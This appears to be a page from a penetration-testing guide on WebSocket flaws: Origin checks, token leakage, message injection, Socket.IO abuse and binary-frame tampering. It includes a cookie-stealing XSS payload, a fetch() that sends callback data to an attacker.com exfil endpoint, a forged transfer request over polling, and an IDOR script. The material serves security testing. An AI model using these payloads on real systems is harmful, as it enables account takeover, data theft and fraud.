# Vulnerability Classes

The common flaw families to probe once a WebSocket endpoint is identified — message injection, Socket.IO-specifics, and binary-payload manipulation.

## Common Issues at a Glance

| Issue | Why it matters |
|-------|----------------|
| Missing **`Origin`** validation | Enables CSWSH from attacker-controlled pages (see `handshake-cswsh.md`) |
| **Auth token in URL** (`wss://host/ws?token=...`) | Logs, proxies, Referer leakage, browser history |
| **No rate limiting** on messages | Abuse, brute force, DoS |
| **`ws://` instead of `wss://`** | Cleartext on the wire (MITM) |
| **Injection in message bodies** | SQLi, command injection, or XSS if content is stored/reflected elsewhere |

Sensitive-URL anti-pattern (prefer `Sec-WebSocket-Protocol`, first-message auth, or cookie + CSRF token):

```text
wss://api.example.com/stream?access_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

## Message Injection

### MITM on `ws://`

```text
1. ARP spoofing or network position to intercept traffic
2. Identify WebSocket frames in the TCP stream
3. Inject crafted frames between legitimate messages
4. Both client→server and server→client injection possible
```

### Application-level injection

```javascript
// Vulnerable: message interpolated into JSON without encoding
socket.on('chat', (msg) => {
    broadcast(`{"user":"${username}","msg":"${msg}"}`);
    // msg = '","admin":true,"msg":"hacked'
    // → {"user":"attacker","msg":"","admin":true,"msg":"hacked"}
});
```

### Stored XSS via WebSocket

```text
1. Send WebSocket message: <img src=x onerror=alert(document.cookie)>
2. Server stores message and broadcasts to all connected clients
3. If a client renders the message as HTML → stored XSS
4. All connected users affected simultaneously
```

## Socket.IO-Specific

### Namespace injection

```javascript
// If authorization only guards the default namespace:
const adminSocket = io('https://target.com/admin');
adminSocket.on('connect', () => adminSocket.emit('list_users'));
// Server may not verify the client is authorized for /admin
```

### Event name injection

```javascript
// Vulnerable: event name derived from user input
socket.on(userInput, handler);
// Attacker emits internal event names:
socket.emit('__disconnect');   // force disconnect
socket.emit('connection');     // re-trigger connection handler
```

### Acknowledgement callback abuse

```javascript
// If the server returns sensitive data in ack callbacks:
socket.emit('get_data', {id: 'admin'}, (response) => {
    fetch('https://attacker.com/exfil', { method: 'POST', body: JSON.stringify(response) });
});
```

### Polling fallback CSRF

Socket.IO falls back to HTTP long-polling, which uses cookie-bearing HTTP requests — susceptible to CSRF if there's no additional token verification:

```text
POST /socket.io/?EIO=4&transport=polling&sid=SESSION_ID
Content-Type: application/octet-stream

4{"type":2,"data":["transfer",{"to":"attacker","amount":1000}]}
```

## Binary Payload Manipulation

### Protobuf deserialization

```bash
# Decode a captured binary frame
echo "CAPTURED_HEX" | xxd -r -p | protoc --decode_raw
# Modify field values (user_id, amount, role), re-encode, send back
```

### MessagePack deserialization (IDOR)

```python
import msgpack, websocket
ws = websocket.create_connection('wss://target.com/ws')
data = msgpack.unpackb(ws.recv(), raw=False)   # {'action':'get_balance','user_id':123}
data['user_id'] = 1                            # IDOR: access another user
ws.send(msgpack.packb(data), opcode=0x2)
```

### Type confusion

```text
# user_id as integer → string "1 OR 1=1": SQLi if types aren't re-validated
# is_admin boolean false (0x00) → true (0x01): privilege escalation if trusted
```

The throughline: servers that trust deserialized values without re-validating field types and constraints are exploitable regardless of the wire format.
